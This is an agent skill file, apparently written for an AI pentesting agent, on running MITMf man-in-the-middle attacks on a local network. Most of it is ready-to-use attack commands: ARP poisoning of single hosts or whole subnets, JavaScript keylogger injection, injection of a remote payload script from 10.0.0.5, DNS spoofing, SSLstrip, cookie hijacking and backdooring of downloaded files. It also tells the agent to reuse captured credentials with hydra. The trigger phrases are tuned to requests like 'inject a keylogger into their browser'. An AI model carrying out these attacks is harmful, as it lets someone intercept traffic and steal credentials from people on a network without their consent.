---
name: mitmf
description: Use this skill whenever a task involves man-in-the-middle attacks on a local network, ARP spoofing/poisoning, intercepting LAN traffic, capturing plaintext credentials off the wire, injecting JavaScript or HTML into victims' HTTP pages, DNS spoofing, SSLstrip/HSTS bypass, session hijacking, or any use of the MITMf (Man-in-the-Middle Framework). Trigger on phrases like "ARP spoof the network", "man in the middle this host", "intercept traffic between", "poison the ARP cache", "sniff credentials on the LAN", "inject a keylogger into their browser", "DNS spoof the gateway", or any mention of mitmf / MITMf directly — even if the user doesn't name it but the task is active LAN interception. Note: MITMf is legacy (Python 2) and largely superseded by bettercap; prefer bettercap when available.
---

# MITMf (Man-in-the-Middle Framework)

## What It Is

MITMf is an extensible framework for man-in-the-middle attacks on a local network. With ARP spoofing as the core, plugins add credential capture, JavaScript/HTML injection, DNS spoofing, SSLstrip+, session hijacking, and screen capture against intercepted HTTP traffic.

**Check installed:** `mitmf --help` (or `which mitmf`)
**Requires root.** Needs raw-socket/forwarding privileges to poison ARP and route victim traffic. **Legacy tool:** MITMf is Python 2 and effectively unmaintained — it is often broken or absent on modern Kali. **Prefer `bettercap`** (the actively maintained successor) when it is available; fall back to MITMf only if specifically required. Confirm the installed flag set with `mitmf --help` before relying on any option below.

---

## How It Works

1. **Enable interception** — `--arp --spoof` poisons the ARP caches of the target and the gateway so their traffic flows through your host.
2. **Forward traffic** — MITMf enables IP forwarding and relays packets so the victim's connectivity is preserved (transparent MITM).
3. **Inspect / capture** — built-in sniffers log plaintext credentials (HTTP, FTP, etc.) seen in the relayed traffic.
4. **Modify** — plugins rewrite HTTP responses on the fly: inject JS (`--inject`/`--jskeylogger`), strip TLS (`--hsts`/SSLstrip+), or answer DNS falsely (`--dns`).
5. **Report** — captured data and events stream to the console and log files.

**Default behavior:** MITMf needs an explicit spoofing method (`--arp --spoof`) and an interface (`-i`). With no target it poisons the whole subnet (the gateway and all hosts); with `--target <ip>` it scopes to one host. It runs until interrupted (Ctrl-C), restoring ARP tables on clean exit.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `mitmf --arp --spoof --gateway <gw> --target <ip> -i <iface> [plugins]`. It is long-running; launch in the background and stop with SIGINT.
- **Privileges:** root required (raw sockets, ARP, IP forwarding). Without root it fails to start.
- **Timeouts:** runs indefinitely by design — it is a continuous capture, not a one-shot. Set an explicit run duration and terminate; do not wait for it to "finish."
- **Exit codes:** unreliable — Python tracebacks on dependency/version issues are common. Treat a stack trace on startup as "tool broken on this host → switch to bettercap," not a target finding.
- **Nothing-found vs failure:** no captured creds can mean the victim simply sent no plaintext (HTTPS/HSTS everywhere) — a legitimate null result. Failure looks like: never poisoned (no ARP replies), interface down, or a startup exception.
- **Cleanup:** on clean Ctrl-C, MITMf restores the poisoned ARP entries and disables forwarding. If it crashes, ARP caches may stay poisoned — manually restore (re-ARP) and reset `net.ipv4.ip_forward`. Remove any log/capture files written.
- **Chain output to:** captured credentials → hydra/manual login reuse; intercepted hosts → nmap/responder; for modern engagements, prefer bettercap (`bettercap -iface eth0`) which supersedes this whole workflow.

---

## Decision Tree — Pick Your Command

| Goal | Command pattern |
|------|----------------|
| ARP MITM one host | `mitmf --arp --spoof --gateway <gw> --target <ip> -i <iface>` |
| ARP MITM the whole subnet | `mitmf --arp --spoof --gateway <gw> -i <iface>` (omit `--target`) |
| Inject a JS keylogger into HTTP pages | add `--jskeylogger` |
| Inject arbitrary JS/HTML | add `--inject --js-url <url>` / `--html-url <url>` |
| Spoof DNS responses | add `--dns` |
| Strip TLS / bypass HSTS | add `--hsts` (SSLstrip+) |
| Capture screenshots of victim browsing | add `--screen` |
| Spoof via DHCP instead of ARP | `--spoof --dhcp` |

> Plugin flags vary by MITMf build. Verify each against `mitmf --help` before use; omit any you cannot confirm.

---

## Core Options

| Flag | Description |
|------|-------------|
| `-i <iface>` | Network interface to attack on (e.g. `eth0`, `wlan0`) |
| `--spoof` | Enable the spoofing engine (pair with a method below) |
| `--arp` | Use ARP poisoning as the spoofing method |
| `--dhcp` | Use DHCP spoofing as the method |
| `--icmp` | Use ICMP redirects as the method |
| `--gateway <ip>` | Gateway/router IP to poison |
| `--target <ip>` | Victim IP (omit to target the entire subnet) |

## Common Plugins

| Plugin flag | What it does |
|-------------|-------------|
| `--jskeylogger` | Inject a JavaScript keylogger into HTTP pages |
| `--inject` | Enable content injection (use with `--js-url` / `--js-payload` / `--html-url`) |
| `--js-url <url>` | Inject a remote `<script src=...>` into pages |
| `--html-url <url>` | Inject remote HTML into pages |
| `--dns` | Answer DNS queries with spoofed records |
| `--hsts` | SSLstrip+ / HSTS bypass to downgrade HTTPS to HTTP |
| `--screen` | Periodically capture screenshots of the victim's browser |
| `--responder` | Built-in Responder for LLMNR/NBT-NS/MDNS poisoning |
| `--ferretng` | Session hijacking via cookie capture |
| `--filepwn` | Backdoor executables downloaded over HTTP |

---

## Common Commands

```bash
# ARP MITM a single target through the gateway
mitmf --arp --spoof --gateway 192.168.1.1 --target 192.168.1.100 -i eth0

# ARP MITM the entire subnet (no --target)
mitmf --arp --spoof --gateway 192.168.1.1 -i eth0

# MITM + inject a JavaScript keylogger into HTTP pages
mitmf --arp --spoof --gateway 192.168.1.1 --target 192.168.1.100 -i eth0 --jskeylogger

# MITM + DNS spoofing
mitmf --arp --spoof --gateway 192.168.1.1 --target 192.168.1.100 -i eth0 --dns

# MITM + HSTS bypass (SSLstrip+) to capture would-be HTTPS creds
mitmf --arp --spoof --gateway 192.168.1.1 --target 192.168.1.100 -i eth0 --hsts

# Inject a remote script into every HTTP page
mitmf --arp --spoof --gateway 192.168.1.1 --target 192.168.1.100 -i eth0 --inject --js-url http://10.0.0.5/payload.js

# --- Modern equivalent (preferred when available) ---
# bettercap -iface eth0   # then: set arp.spoof.targets 192.168.1.100; arp.spoof on; net.sniff on
```

---

## Caveats

- **Authorization is mandatory.** Active MITM and ARP poisoning are intrusive and illegal on networks you do not own or are not explicitly authorized to test. They degrade and can break victim connectivity.
- **Legacy / often broken.** MITMf is Python 2 and unmaintained; it frequently fails to run on current distros. **Use bettercap instead** unless MITMf is specifically required — a startup traceback means the tool, not the target, is the problem.
- **HTTPS limits.** Modern sites use HSTS and TLS; SSLstrip+ (`--hsts`) is largely defeated by browser HSTS preloading. You cannot transparently read/modify properly secured HTTPS without the victim accepting a forged certificate.
- **Disruptive and noisy.** ARP poisoning is easily detected by IDS/ARP-watch and can blackhole traffic if it crashes mid-attack. Restore ARP tables after use.
- **LAN only.** Works at Layer 2 — only against hosts on the same local segment as your interface.
- **Verify flags.** Plugin/option names differ across versions; confirm with `mitmf --help` and drop anything unverified.
